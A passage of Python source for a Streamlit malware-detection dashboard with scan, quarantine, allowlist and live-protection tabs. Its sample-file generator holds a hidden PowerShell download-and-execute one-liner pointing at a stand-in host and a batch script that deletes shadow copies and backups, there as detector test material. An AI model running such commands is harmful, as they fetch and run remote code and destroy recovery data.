"""Streamlit dashboard.   Run with:  streamlit run dashboard.py

Tabs
  Overview          live counts, verdict mix, which layers fired, timeline, alerts, activity log
  Scan files        upload one or many files -> verdict, layers, risk gauge, red flags, AI explanation,
                    archive contents, downloadable HTML/JSON report
  Live protection   start/stop the real-time folder watcher (with ransomware canaries) and run a
                    SAFE ransomware simulation to watch the behaviour engine react
  Quarantine        restore / restore & trust / delete
  Allowlist         trusted files
  Model lab         model comparison, ROC curves, threshold trade-off, tamper robustness, goodware
  Intel & rules     threat-intel hashes, YARA rules, engine self-integrity
Shares events.jsonl, allowlist.json, quarantine/ and model.joblib with scanner.py.
"""
import hashlib
import uuid
import html
import json
import os
import subprocess
import sys
import shutil
import tempfile
from collections import Counter
from datetime import datetime
from pathlib import Path

import pandas as pd
import plotly.graph_objects as go
import streamlit as st

import allowlist
import behavior
import config
import heuristics
import integrity
import report
import scanner
import threatintel
import vault
import yara_engine
from explain import describe_contributions, explain

st.set_page_config(page_title="NGMD · Malware Defense", page_icon="🛡️", layout="wide")

# Status colours (reserved for verdicts; always shown with an icon + label) and the
# fixed categorical order for series (validated palette, see dataviz reference).
GOOD, WARN, CRIT, INFO = "#0aac23", "#fbb315", "#dc3c3d", "#257de0"
SERIES = ["#257de0", "#f47230", "#00b894", "#f2a600", "#ee7fac", "#008a17", "#6a4ce2", "#ec4647"]
REFRESH_SECONDS = 2
SEVERITY = {"high": ("🔴", "High", CRIT), "medium": ("🟠", "Medium", "#f18a59"),
            "low": ("🟡", "Low", WARN), "info": ("ℹ️", "Info", "#8b8d98")}
VERDICT = {"allow": ("✅", "Allowed", GOOD), "suspicious": ("⚠️", "Suspicious", WARN),
           "block": ("🚨", "Blocked", CRIT)}

st.markdown("""<style>
.block-container{padding-top:1.6rem}
div[data-testid="stMetricValue"]{font-size:1.9rem}
.ngmd-pill{display:inline-block;padding:2px 10px;border-radius:999px;font-size:.8rem;font-weight:600;
           border:1px solid rgba(128,128,128,.35);margin-right:6px}
</style>""", unsafe_allow_html=True)


# ------------------------------------------------------------------ helpers
def show_chart(fig, key=None):
    fig.update_layout(font=dict(family="Segoe UI, system-ui, sans-serif"),
                      paper_bgcolor="rgba(0,0,0,0)", plot_bgcolor="rgba(0,0,0,0)")
    fig.update_xaxes(gridcolor="rgba(128,128,128,.18)", zerolinecolor="rgba(128,128,128,.35)")
    fig.update_yaxes(gridcolor="rgba(128,128,128,.18)", zerolinecolor="rgba(128,128,128,.35)")
    try:
        st.plotly_chart(fig, width="stretch", key=key, config={"displaylogo": False})
    except TypeError:
        st.plotly_chart(fig, use_container_width=True, key=key)


def show_table(df, **kw):
    try:
        st.dataframe(df, width="stretch", hide_index=True, **kw)
    except TypeError:
        st.dataframe(df, use_container_width=True, hide_index=True, **kw)


def banner(color, title, text):
    st.markdown(
        f"""<div style="border-left:8px solid {color};background:{color}1f;
        padding:16px 22px;border-radius:10px;margin:6px 0 18px 0;">
        <div style="font-size:1.6rem;font-weight:700;line-height:1.3;">{title}</div>
        <div style="font-size:1.02rem;opacity:.88;margin-top:4px;">{text}</div></div>""",
        unsafe_allow_html=True)


def human_bytes(n):
    n = float(n)
    for unit in ("bytes", "KB", "MB", "GB"):
        if n < 1024 or unit == "GB":
            return f"{n:,.0f} {unit}" if unit == "bytes" else f"{n:,.1f} {unit}"
        n /= 1024


def live_fragment(fn):
    """Re-run this block every few seconds without reloading the whole page."""
    frag = getattr(st, "fragment", None) or getattr(st, "experimental_fragment", None)
    if frag is None:
        return fn
    return frag(run_every=REFRESH_SECONDS if live else None)(fn)


COLS = ["time", "action", "file", "reason", "layers", "risk", "ml_probability", "sha256", "severity",
        "indicator"]
RESULT_LABEL = {"clean": "✅ Allowed", "suspicious": "⚠️ Suspicious", "flagged": "🚨 Blocked",
                "quarantined": "🔒 Quarantined", "alert": "🔔 Behaviour alert", "lockdown": "🛑 Lockdown",
                "allowlisted": "🤝 Trusted (allowlisted)", "allowlist_removed": "↩️ Trust removed",
                "restored": "↩️ Restored", "deleted": "🗑️ Deleted", "watch_started": "🛰️ Protection on",
                "watch_stopped": "⏹️ Protection off", "intel_updated": "📥 Threat intel updated",
                "integrity_sealed": "🔏 Engine sealed"}
STATE = {"clean": "allowed", "restored": "allowed",
         "suspicious": "suspicious", "flagged": "blocked", "quarantined": "blocked", "deleted": "blocked"}


DEMO = config.DEMO_MODE
SID = st.session_state.setdefault("sid", uuid.uuid4().hex[:12])


def log_event(event):
    """Log an action. In demo mode, tag it with this visitor's session so others never see it."""
    if DEMO:
        event["session"] = SID
    scanner.log(event)


def load_events():
    if not config.LOG.exists():
        return pd.DataFrame(columns=COLS)
    rows = []
    for line in config.LOG.read_text(encoding="utf-8").splitlines():
        try:
            rows.append(json.loads(line))
        except json.JSONDecodeError:
            pass                      # half-written line; picked up on next refresh
    df = pd.DataFrame(rows)
    for c in COLS:
        if c not in df:
            df[c] = None
    if DEMO and "session" in df:          # public demo: other visitors' scans stay private
        df = df[df["session"].isna() | (df["session"] == SID)].reset_index(drop=True)
    return df


def load_report(name):
    p = config.REPORTS / name
    try:
        return json.loads(p.read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError):
        return None


# ---------------------------------------------------------------- watcher
def watcher_status():
    """(running, pid, folder) for the background watcher started from here or the CLI."""
    try:
        pid_s, folder = behavior.PID_FILE.read_text(encoding="utf-8").split("\n", 1)
        pid = int(pid_s)
    except (OSError, ValueError):
        return False, None, None
    try:
        import psutil
        alive = psutil.pid_exists(pid) and "python" in psutil.Process(pid).name().lower()
    except Exception:
        alive = False
    return alive, pid, folder.strip()


def start_watcher(folder):
    log = open(config.BASE / "watcher.log", "a", encoding="utf-8")
    flags = 0
    if sys.platform == "win32":
        flags = subprocess.CREATE_NEW_PROCESS_GROUP | subprocess.CREATE_NO_WINDOW
    subprocess.Popen([sys.executable, "-u", str(config.BASE / "scanner.py"), "watch", str(folder)],
                     cwd=str(config.BASE), stdout=log, stderr=log, creationflags=flags)


def stop_watcher():
    running, pid, folder = watcher_status()
    if pid:
        try:
            import psutil
            psutil.Process(pid).terminate()
        except Exception:
            pass
    if folder:
        behavior.remove_canaries(folder)
        log_event({"action": "watch_stopped", "folder": folder})
    try:
        behavior.PID_FILE.unlink()
    except OSError:
        pass


# ------------------------------------------------------------------ sidebar
st.sidebar.markdown("## 🛡️ NGMD")
st.sidebar.caption("Next-Gen Malware Detection & Prevention")
live = st.sidebar.toggle(f"Live updates (every {REFRESH_SECONDS} s)", value=True)
status = scanner.engine_status()
running, _, wfolder = watcher_status()
st.sidebar.markdown(
    ("🟢 **Real-time protection ON**" if running else "⚪ Real-time protection off")
    + (f"  \n`{Path(wfolder).name}`" if running and wfolder else ""))
if status["model"]:
    m = status["model_metrics"] or {}
    st.sidebar.success(f"AI: {status['model']} · {status['model_features']} features"
                       + (f" · {m['accuracy']:.1%} test accuracy" if m.get("accuracy") else ""))
else:
    st.sidebar.warning(status["model_error"] or "No AI model yet. Run train_model.py.")
st.sidebar.markdown(
    f"🔎 YARA: **{status['yara_rules']}** rules ({status['yara_backend']})  \n"
    f"☣️ Threat intel: **{status['known_bad_hashes']:,}** hashes  \n"
    f"🔒 Quarantine: **{status['quarantined']}** · 🤝 Allowlist: **{status['allowlist']}**")
integ = status["integrity"]
if integ["status"] == "tampered":
    st.sidebar.error("Engine files changed since sealing: " + ", ".join(integ["changed"]))
elif integ["status"] == "ok":
    st.sidebar.caption("🔏 Engine integrity verified")
with st.sidebar.expander("How verdicts work"):
    st.markdown("""
**✅ Allow:** low risk (or you trust the file).
**⚠️ Suspicious:** warn the user, leave the file in place.
**🚨 Block:** quarantine it.

The **overall risk** is the AI score, *raised* (never lowered) by heuristic red flags.
Known-bad hashes and YARA *block* rules block immediately. Heuristics alone can warn but never
block. A file **validly signed** (verified by Windows) can be warned about but isn't auto-blocked
by statistics alone. An archive is as bad as its worst file. Your **allowlist** always wins.
""")

st.title("Next-Gen Malware Detection & Prevention")
if DEMO:
    st.info("**Public demo.** Files you upload are analysed and then deleted right away: nothing is kept on "
            "the server or ever run, and only you see your own scans. Server-wide settings are read-only "
            f"here, and uploads are limited to {config.DEMO_MAX_UPLOAD_MB} MB. This server runs Linux, so "
            "Windows can't verify digital signatures here. Source code and results: "
            "[github.com/aqeelahmed4218/ngmd](https://github.com/aqeelahmed4218/ngmd)", icon="🌐")
tabs = st.tabs(["📊 Overview", "🔍 Scan files", "🛰️ Live protection", "🔒 Quarantine",
                "🤝 Allowlist", "🧠 Model lab", "📚 Intel & rules"])
(tab_over, tab_scan, tab_live, tab_quar, tab_allow, tab_lab, tab_intel) = tabs


# ----------------------------------------------------------------- Overview
@live_fragment
def overview():
    ev = load_events()
    st.caption(f"Last updated {datetime.now():%H:%M:%S}"
               + (f" · refreshing every {REFRESH_SECONDS} s" if live else " · live updates off"))
    if len(ev):
        ev["File"] = (ev["file"].fillna("").astype(str).str.replace("\\", "/", regex=False)
                      .str.split("/").str[-1])
        sha = ev["sha256"].fillna("").astype(str)
        ev["key"] = sha.where(sha != "", ev["File"])

    # Count each distinct file once, by its latest outcome.
    counts = {"allowed": 0, "suspicious": 0, "blocked": 0}
    state, before_trust = {}, {}
    if len(ev):
        for k, action in zip(ev["key"], ev["action"]):
            if action == "allowlisted":
                if k in state:
                    before_trust[k], state[k] = state[k], "allowed"
            elif action == "allowlist_removed":
                if k in state:
                    state[k] = before_trust.pop(k, "suspicious")
            elif action in STATE:
                state[k] = STATE[action]
        for v in state.values():
            counts[v] += 1
    alerts = ev[ev["action"] == "alert"] if len(ev) else ev

    c1, c2, c3, c4, c5 = st.columns(5)
    c1.metric("Files scanned", sum(counts.values()), help="Distinct files, counted once by their latest result")
    c2.metric("✅ Allowed", counts["allowed"])
    c3.metric("⚠️ Suspicious", counts["suspicious"])
    c4.metric("🚨 Blocked", counts["blocked"])
    c5.metric("🔔 Behaviour alerts", len(alerts))

    if not len(ev):
        st.info("No activity yet. Scan a file in **Scan files**, switch on **Live protection**, or run "
                "`python scanner.py scan <file>`. Results appear here automatically.")
        return

    if len(alerts):
        last = alerts.iloc[-1]
        sev = str(last.get("severity") or "medium")
        icon = {"critical": "🛑", "high": "🔴", "medium": "🟠"}.get(sev, "🔔")
        st.warning(f"{icon} **Latest behaviour alert ({sev}, {str(last['time']).replace('T', ' ')}):** "
                   f"{last['reason']}")

    left, right = st.columns(2)
    with left:
        if sum(counts.values()):
            labels = ["✅ Allowed", "⚠️ Suspicious", "🚨 Blocked"]
            fig = go.Figure(go.Pie(
                labels=labels, values=[counts["allowed"], counts["suspicious"], counts["blocked"]], hole=.64,
                marker=dict(colors=[GOOD, WARN, CRIT]),
                textinfo="label+value", sort=False,
                hovertemplate="%{label}: %{value} files (%{percent})<extra></extra>"))
            fig.update_layout(title="Verdicts (distinct files)", showlegend=False, height=330,
                              margin=dict(t=50, b=10, l=10, r=10),
                              annotations=[dict(text=f"{sum(counts.values())}<br>files", showarrow=False,
                                                font=dict(size=18))])
            show_chart(fig, key="ov_donut")
    with right:
        layers = Counter()
        bad = {k for k, v in state.items() if v in ("suspicious", "blocked")}
        if bad:
            tev = ev[ev["action"].isin(["quarantined", "flagged", "suspicious"]) & ev["key"].isin(bad)]
            for ls in tev.drop_duplicates("key", keep="last")["layers"]:
                layers.update(ls if isinstance(ls, list) else ["Other"])
        if layers:
            names, vals = zip(*layers.most_common())
            fig = go.Figure(go.Bar(x=list(vals), y=list(names), orientation="h", marker_color=INFO,
                                   marker_line_width=0,
                                   hovertemplate="%{y}: involved in %{x} file(s)<extra></extra>"))
            fig.update_layout(title="Which defense layers raised the alarm", height=330, bargap=0.35,
                              margin=dict(t=50, b=10, l=10, r=10), yaxis=dict(autorange="reversed"),
                              xaxis=dict(dtick=1))
            show_chart(fig, key="ov_layers")
        else:
            st.info("No suspicious or blocked files right now.")

    # timeline of detections
    tl = ev[ev["action"].isin(["clean", "suspicious", "flagged", "quarantined", "alert"])].copy()
    if len(tl) >= 2:
        tl["t"] = pd.to_datetime(tl["time"], errors="coerce")
        span = (tl["t"].max() - tl["t"].min())
        freq = "min" if span < pd.Timedelta(hours=3) else ("h" if span < pd.Timedelta(days=4) else "D")
        tl["bucket"] = tl["t"].dt.floor(freq)
        tl["kind"] = tl["action"].map({"clean": "✅ Allowed", "suspicious": "⚠️ Suspicious",
                                       "flagged": "🚨 Blocked", "quarantined": "🚨 Blocked",
                                       "alert": "🔔 Behaviour alert"})
        piv = tl.pivot_table(index="bucket", columns="kind", values="action", aggfunc="count").fillna(0)
        fig = go.Figure()
        for kind, color in [("✅ Allowed", GOOD), ("⚠️ Suspicious", WARN), ("🚨 Blocked", CRIT),
                            ("🔔 Behaviour alert", SERIES[6])]:
            if kind in piv:
                fig.add_trace(go.Bar(x=piv.index, y=piv[kind], name=kind, marker_color=color,
                                     hovertemplate="%{x}<br>" + kind + ": %{y}<extra></extra>"))
        fig.update_layout(barmode="stack", title="Activity over time", height=280, hovermode="x unified",
                          margin=dict(t=50, b=10, l=10, r=10), legend=dict(orientation="h", y=1.12, x=1,
                                                                           xanchor="right"))
        show_chart(fig, key="ov_timeline")

    st.subheader("Recent activity")
    risk = pd.to_numeric(ev["risk"], errors="coerce")
    risk = risk.fillna(pd.to_numeric(ev["ml_probability"], errors="coerce"))
    t = pd.DataFrame({
        "Time": ev["time"].astype(str).str.replace("T", " "),
        "Result": ev["action"].map(RESULT_LABEL).fillna(ev["action"]),
        "File": ev["File"],
        "Risk": risk * 100,
        "Details": ev["reason"].fillna(""),
    }).iloc[::-1].head(300)
    show_table(t, column_config={
        "Risk": st.column_config.ProgressColumn(
            "Risk", min_value=0, max_value=100, format="%.0f%%",
            help="Overall risk score: AI score raised by heuristic red flags")})


with tab_over:
    overview()


# ------------------------------------------------------------------- Scan
def layer_card(col, step, title, status_txt, detail, state):
    icon = {"ok": "✅", "bad": "🚨", "warn": "⚠️", "na": "➖", "good": "🛡️"}[state]
    with col, st.container(border=True):
        st.markdown(f"**{step} {title}**")
        st.markdown(f"<div style='font-size:1.12rem;font-weight:700;margin:2px 0 6px'>{icon} {html.escape(status_txt)}</div>",
                    unsafe_allow_html=True)
        st.caption(detail)


def risk_gauge(risk, warn, block, title):
    pct, w, b = risk * 100, warn * 100, block * 100
    color = CRIT if risk >= block else (WARN if risk >= warn else GOOD)
    fig = go.Figure(go.Indicator(
        mode="gauge+number", value=pct, number={"suffix": "%", "font": {"size": 44}},
        title={"text": title},
        gauge={"axis": {"range": [0, 100]}, "bar": {"color": color, "thickness": .35},
               "steps": [{"range": [0, w], "color": "rgba(10,172,35,.18)"},
                         {"range": [w, b], "color": "rgba(251,179,21,.22)"},
                         {"range": [b, 100], "color": "rgba(220,60,61,.20)"}],
               "threshold": {"line": {"color": CRIT, "width": 4}, "thickness": .85, "value": b}}))
    fig.update_layout(height=290, margin=dict(t=60, b=10, l=30, r=30))
    return fig


def influence_chart(d):
    d = d.iloc[::-1]
    colors = [CRIT if v > 0 else GOOD for v in d["impact"]]
    fig = go.Figure(go.Bar(
        x=d["impact"], y=d["label"] + "  =  " + d["value_str"], orientation="h", marker_color=colors,
        customdata=d[["explanation", "direction"]].values,
        hovertemplate="<b>%{y}</b><br>Pushed the result <b>%{customdata[1]}</b><br>"
                      "%{customdata[0]}<extra></extra>"))
    fig.update_layout(height=60 + 46 * len(d), margin=dict(t=30, b=50, l=10, r=10), bargap=0.35,
                      xaxis=dict(title="← makes it look safer      |      makes it look riskier →",
                                 zeroline=True, zerolinewidth=2),
                      yaxis=dict(automargin=True))
    return fig


def flags_chart(findings):
    f = [x for x in findings if x["points"] > 0][::-1]
    fig = go.Figure(go.Bar(
        x=[x["points"] for x in f], y=[x["title"] for x in f], orientation="h",
        marker_color=[SEVERITY[x["severity"]][2] for x in f],
        customdata=[[heuristics.wrap(x["detail"]), SEVERITY[x["severity"]][1]] for x in f],
        hovertemplate="<b>%{y}</b> (%{customdata[1]} concern)<br>%{customdata[0]}<extra></extra>"))
    fig.update_layout(height=70 + 44 * len(f), margin=dict(t=20, b=50, l=10, r=10), bargap=0.35,
                      xaxis=dict(title="How much it adds to the heuristic score",
                                 range=[0, max(0.6, max(x["points"] for x in f) + .05)]),
                      yaxis=dict(automargin=True))
    return fig


def run_scan(name, data):
    """Analyse uploaded bytes once per session (cached by hash + name)."""
    key = hashlib.sha256(data).hexdigest() + "|" + name
    cache = st.session_state.setdefault("scans", {})
    if key not in cache:
        tmp = Path(tempfile.mkdtemp(prefix="ngmd-up-")) / Path(name).name
        tmp.write_bytes(data)
        info = scanner.analyze(tmp)
        contrib = None
        if info["ml_prob"] is not None:
            try:
                b = scanner.get_bundle()
                contrib = explain(b["model"], info["row"], bundle=b)
            except Exception:
                contrib = None
        if DEMO:                              # public demo: the upload never stays on the server
            shutil.rmtree(tmp.parent, ignore_errors=True)
        cache[key] = {"info": info, "contrib": contrib, "tmp": str(tmp), "logged": False, "quarantined": False}
    return key, cache[key]


def verdict_banner(info, d):
    name = html.escape(info["file"])
    why = html.escape("; ".join(d["reasons"]))
    if d["verdict"] == "block":
        banner(CRIT, "🚨 Blocked: threat detected",
               f"<b>{name}</b> looks dangerous and should be quarantined. Reason: {why}.")
    elif d["verdict"] == "suspicious":
        banner(WARN, "⚠️ Suspicious: be careful",
               f"<b>{name}</b> shows warning signs, but not enough to block it automatically. "
               f"Reason: {why}. Don't open it unless you trust where it came from.")
    elif d["trusted"]:
        banner(INFO, "🤝 Trusted file", f"<b>{name}</b> is on your allowlist, so it is always allowed.")
    elif not info["is_pe"] and info["heur_score"] <= 0 and not info.get("children"):
        banner(GOOD, "✅ No threats found",
               f"<b>{name}</b> matched no threats. It isn't a Windows program, so the AI check didn't apply.")
    else:
        banner(GOOD, "✅ Looks safe", f"<b>{name}</b> passed every check.")


def detail_view(key, entry, warn, block):
    info = entry["info"]
    info["allowlisted"] = allowlist.contains(info["sha256"])
    d = scanner.decide(info, warn, block)
    info["decision"] = d
    verdict, reasons, layers = d["verdict"], d["reasons"], d["layers"]
    heur = info["heuristics"]
    if not entry["logged"]:
        log_event({"action": {"allow": "clean", "suspicious": "suspicious", "block": "flagged"}[verdict],
                     "file": info["file"], "reason": "; ".join(reasons), "layers": layers,
                     **scanner.result_fields(info)})
        entry["logged"] = True

    verdict_banner(info, d)

    # ---- the defense layers
    st.markdown("#### How it was checked")
    c = st.columns(5)
    layer_card(c[0], "1️⃣", "Threat intel",
               "Known malware" if info["hash_hit"] else "Not listed",
               (info.get("intel_label") or "") if info["hash_hit"]
               else f"Fingerprint checked against {threatintel.count():,} known-bad hashes.",
               "bad" if info["hash_hit"] else "ok")
    ywarn = info.get("yara_warn") or []
    layer_card(c[1], "2️⃣", "Signature rules",
               "Rule matched" if info["yara"] else ("Hint matched" if ywarn else "No rules triggered"),
               ("Matched: " + ", ".join(info["yara"])) if info["yara"]
               else (("Hunting rule: " + ", ".join(ywarn)) if ywarn
                     else f"{yara_engine.rule_count()} YARA rules for known threat patterns."),
               "bad" if info["yara"] else ("warn" if ywarn else "ok"))
    if info["ml_prob"] is None:
        msg = (scanner.model_error() or "Train the model first.") if not info["model_ready"] \
            else "The AI model only analyses Windows programs (.exe / .dll)."
        layer_card(c[2], "3️⃣", "AI analysis", "Not applicable", msg, "na")
    else:
        p = info["ml_prob"]
        layer_card(c[2], "3️⃣", "AI analysis", f"{p * 100:.0f}% risk",
                   f"{(scanner.get_bundle() or {}).get('model_name', 'Model')} trained on thousands of programs.",
                   "bad" if p >= block else ("warn" if p >= warn else "ok"))
    n_flags = sum(1 for f in heur["findings"] if f["points"] > 0)
    layer_card(c[3], "4️⃣", "Heuristic red flags",
               f"{n_flags} red flag{'s' if n_flags != 1 else ''}" if n_flags else "No red flags",
               "Packing, risky functions, file-name tricks, script & PDF tricks, suspicious addresses.",
               "warn" if n_flags else "ok")
    sig = info.get("signature")
    if sig:
        st_map = {"valid": ("good", "Valid signature"), "invalid": ("bad", "Broken signature"),
                  "untrusted": ("warn", "Untrusted signer"), "unsigned": ("na", "Not signed"),
                  "present": ("na", "Signed (unverified)"), "error": ("na", "Couldn't check")}
        state_, label = st_map.get(sig["status"], ("na", sig["status"]))
        layer_card(c[4], "5️⃣", "Digital signature", label,
                   (f"{sig['signer']}. " if sig.get("signer") else "") + sig["message"], state_)
    elif info.get("children") is not None and info.get("archive"):
        a = info["archive"]
        layer_card(c[4], "5️⃣", "Archive contents", f"{a['members']} file(s) inside",
                   "Each file inside was unpacked to a private temp folder and scanned.",
                   "warn" if verdict != "allow" else "ok")
    else:
        layer_card(c[4], "5️⃣", "File type", info["type"]["label"],
                   f"Identified from the content, not the name. Randomness {info['type']['entropy']:.2f}/8.", "ok")

    # ---- gauge + scores
    g, s = st.columns([3, 2])
    with g:
        title = "Overall risk score" + ("" if info["ml_prob"] is not None else " (heuristics only)")
        definitive = {"YARA signature", "Threat intel (hash)"} & set(layers)
        if definitive and verdict == "block":
            title = "Risk score · blocked anyway: " + " + ".join(sorted(definitive)).lower() + " match"
        show_chart(risk_gauge(info["risk"], warn, block, title), key=f"gauge_{key}")
        st.caption("🟢 allow · 🟠 warn · 🔴 block. The red line is where blocking starts. "
                   "Move the threshold slider above to see how the verdict changes.")
    with s:
        st.markdown("#### Score breakdown")
        m1, m2, m3 = st.columns(3)
        m1.metric("AI score", "n/a" if info["ml_prob"] is None else f"{info['ml_prob'] * 100:.0f}%")
        m2.metric("Heuristics", f"{info['heur_score'] * 100:.0f}%")
        m3.metric("Overall", f"{info['risk'] * 100:.0f}%")
        st.caption("Overall = AI score, **raised** (never lowered) by heuristic red flags.")
        st.markdown(f"**Name:** {html.escape(info['file'])}  \n**Size:** {human_bytes(info['size'])}  \n"
                    f"**Type:** {info['type']['label']} (detected from content)  \n"
                    f"**Randomness (entropy):** {info['type']['entropy']:.2f} / 8  \n"
                    f"**Fingerprint:** `{info['sha256'][:16]}…`  \n**Scan time:** {info.get('scan_ms', 0):.0f} ms")

    # ---- archive members
    if info.get("children"):
        st.markdown("#### Files inside the archive")
        rows = []
        for ch in info["children"]:
            cd = ch["decision"]
            ic, lab, _ = VERDICT[cd["verdict"]]
            rows.append({"File": ch["file"], "Result": f"{ic} {lab}", "Type": ch["type"]["label"],
                         "Risk": ch["risk"] * 100, "Why": "; ".join(cd["reasons"])})
        show_table(pd.DataFrame(rows), column_config={"Risk": st.column_config.ProgressColumn(
            "Risk", min_value=0, max_value=100, format="%.0f%%")})
        if info["archive"].get("skipped"):
            st.caption("Not unpacked: " + ", ".join(info["archive"]["skipped"][:10]))

    # ---- heuristic findings
    st.markdown("#### What else did we notice?")
    findings = heur["findings"]
    if not findings:
        st.success("Nothing unusual in the file's structure, name or contents.")
    else:
        if any(f["points"] > 0 for f in findings):
            show_chart(flags_chart(findings), key=f"flags_{key}")
            st.caption("**Hover over a bar** for a plain-English explanation.")
        for f in findings:
            icon, label, _ = SEVERITY[f["severity"]]
            st.markdown(f"- {icon} **{f['title']}** ({label}). {f['detail']}")

    # ---- why did the AI decide this?
    if entry["contrib"] is not None:
        df = describe_contributions(info["row"], entry["contrib"])
        method = entry["contrib"].attrs.get("method", "SHAP")
        st.markdown("#### Why did the AI decide this?")
        st.caption(f"Each bar is one property of the file ({method} attribution). 🔴 Red pushes toward "
                   "“malware”, 🟢 green toward “safe”. **Hover over a bar** for an explanation.")
        show_chart(influence_chart(df), key=f"influence_{key}")
        st.markdown("**In short:**")
        for _, r in df.head(3).iterrows():
            icon = "🔴" if r["impact"] > 0 else "🟢"
            st.markdown(f"- {icon} **{r['label']}** ({r['value_str']}) pushed the result "
                        f"*{r['direction']}*. {r['explanation']}")
        with st.expander("Technical details"):
            tech = df[["feature", "value_str", "impact"]].rename(
                columns={"feature": "Field", "value_str": "Value", "impact": f"{method} impact"})
            show_table(tech)
            st.code(f"SHA-256: {info['sha256']}")

    # ---- actions
    st.divider()
    summ = scanner.summary(info)
    a1, a2, a3, a4 = st.columns([2, 3, 2, 2])
    a3.download_button("📄 HTML report", report.html_report([summ]), file_name=f"{info['file']}.report.html",
                       mime="text/html", key=f"rep_{key}")
    a4.download_button("🧾 JSON", json.dumps(summ, indent=2, default=str), file_name=f"{info['file']}.scan.json",
                       mime="application/json", key=f"json_{key}")
    if d["trusted"]:
        if a1.button("Remove from allowlist", key=f"un_{key}"):
            allowlist.remove(info["sha256"])
            log_event({"action": "allowlist_removed", "file": info["file"], "sha256": info["sha256"]})
            st.rerun()
    elif verdict in ("suspicious", "block"):
        if entry["quarantined"]:
            a1.success("🔒 Quarantined." + (" (Demo: the upload was deleted from the server.)" if DEMO else ""))
        else:
            if a1.button("🔒 Quarantine this file", type="primary", key=f"q_{key}"):
                if DEMO:      # the upload was already deleted after analysis; record the action only
                    log_event({"action": "quarantined", "file": info["file"], "reason": "; ".join(reasons),
                               "layers": layers, **scanner.result_fields(info)})
                else:
                    scanner.quarantine(entry["tmp"], "; ".join(reasons), layers=layers,
                                       **scanner.result_fields(info))
                entry["quarantined"] = True
                st.rerun()
            if DEMO:
                a2.caption("In the full app you could also mark it safe (allowlist) or keep it in the "
                           "encrypted quarantine vault. In this demo the upload is already deleted.")
            elif a2.button("✅ This is safe: add to allowlist", key=f"a_{key}",
                         help="Report a false positive. This exact file will always be allowed."):
                allowlist.add(info["sha256"], info["file"], "marked safe from the dashboard")
                log_event({"action": "allowlisted", "file": info["file"], "sha256": info["sha256"]})
                st.rerun()


with tab_scan:
    st.markdown("Upload files to check them. **Files are analysed, never run.** ZIP archives and Office "
                "documents are opened and every file inside is checked too. Every scan appears in Overview.")
    warn_pct, block_pct = st.slider(
        "Verdict thresholds: warn at the left handle, block at the right handle", 10, 99,
        (int(config.WARN_THRESHOLD * 100), int(config.BLOCK_THRESHOLD * 100)), format="%d%%",
        help="Below the left handle: allow. Between the handles: suspicious (warn). "
             "Above the right handle: block. Lower values catch more threats but raise more false alarms "
             "(see the trade-off chart in Model lab).")
    warn, block = warn_pct / 100, block_pct / 100
    ups = st.file_uploader("Choose files to scan", accept_multiple_files=True)

    if ups:
        entries = []
        with st.spinner(f"Scanning {len(ups)} file(s)…"):
            for up in ups:
                if DEMO and up.size > config.DEMO_MAX_UPLOAD_MB * 1024 * 1024:
                    st.warning(f"{up.name} is larger than {config.DEMO_MAX_UPLOAD_MB} MB, the demo's limit. "
                               "Run the project locally to scan bigger files.")
                    continue
                entries.append(run_scan(up.name, up.getvalue()))
        if not entries:
            st.stop()
        if len(entries) > 1:
            rows = []
            for key, e in entries:
                inf = e["info"]
                inf["allowlisted"] = allowlist.contains(inf["sha256"])
                dd = scanner.decide(inf, warn, block)
                ic, lab, _ = VERDICT[dd["verdict"]]
                rows.append({"File": inf["file"], "Result": f"{ic} {lab}" + (" (trusted)" if dd["trusted"] else ""),
                             "Type": inf["type"]["label"], "Risk": inf["risk"] * 100,
                             "Why": "; ".join(dd["reasons"])})
            st.markdown(f"#### {len(entries)} files scanned")
            show_table(pd.DataFrame(rows), column_config={"Risk": st.column_config.ProgressColumn(
                "Risk", min_value=0, max_value=100, format="%.0f%%")})
            summaries = []
            for key, e in entries:
                e["info"]["decision"] = scanner.decide(e["info"], warn, block)
                summaries.append(scanner.summary(e["info"]))
            st.download_button("📄 Download combined HTML report", report.html_report(summaries),
                               file_name="scan_report.html", mime="text/html")
            names = [e["info"]["file"] for _, e in entries]
            pick = st.selectbox("Show details for", range(len(entries)), format_func=lambda i: names[i])
            key, entry = entries[pick]
        else:
            key, entry = entries[0]
        detail_view(key, entry, warn, block)
    else:
        with st.expander("🧪 No test files at hand? Generate safe samples"):
            st.markdown("These are **harmless text files** that imitate what each layer looks for. "
                        "Download one and upload it above.")
            samples = {
                "eicar_identifier.txt": "Industry test identifier: EICAR-STANDARD-ANTIVIRUS-TEST-FILE\n",
                "invoice.pdf.ps1": "# demo only\npowershell -w hidden -ep bypass -c \"IEX (New-Object "
                                   "Net.WebClient).DownloadString('http://example.invalid/a')\"\n",
                "ransom_note.txt": "Your files have been encrypted! Your important files are locked. "
                                   "Pay 0.1 bitcoin and install Tor Browser to decrypt them.\n",
                "cleanup.bat": "@echo off\nvssadmin delete shadows /all /quiet\nwbadmin delete catalog -quiet\n",
                "hello.txt": "Just a normal note. Nothing to see here.\n",
            }
            cols = st.columns(len(samples))
            for col, (n, body) in zip(cols, samples.items()):
                col.download_button(n, body, file_name=n, key=f"sample_{n}")


# ---------------------------------------------------------- Live protection
with tab_live:
    st.markdown("Real-time protection watches a folder: every new file is scanned the moment it lands, and "
                "the **behaviour engine** looks for ransomware-like activity using **canary files** "
                "(hidden decoys), **entropy jumps** (a document suddenly becoming random = encrypted), "
                "**rename bursts** and **write bursts**. A serious alert triggers a 10-minute **lockdown** "
                "in which even 'suspicious' files are quarantined.")
    running, pid, wfolder = watcher_status()
    c1, c2 = st.columns([3, 2])
    with c1, st.container(border=True):
        if running:
            st.markdown(f"### 🟢 Protection is ON\nWatching `{Path(wfolder).name if DEMO else wfolder}` "
                        f"(process {pid})")
            if st.button("⏹️ Stop protection"):
                stop_watcher()
                st.rerun()
        else:
            st.markdown("### ⚪ Protection is off")
            if DEMO:
                folder = str(behavior.DEMO_DIR)
                st.caption("In the public demo, protection watches the safe `demo_sandbox` folder.")
            else:
                folder = st.text_input("Folder to protect", value=str(behavior.DEMO_DIR),
                                       help="Any folder works. The demo sandbox is a safe place to experiment.")
            if st.button("▶️ Start protection", type="primary"):
                if Path(folder).resolve() == behavior.DEMO_DIR.resolve():
                    behavior.prepare_demo()
                if not Path(folder).is_dir():
                    st.error("That folder doesn't exist.")
                else:
                    start_watcher(folder)
                    import time as _t
                    with st.spinner("Starting protection…"):
                        for _ in range(80):       # the watcher writes its PID file once it is running
                            if watcher_status()[0]:
                                break
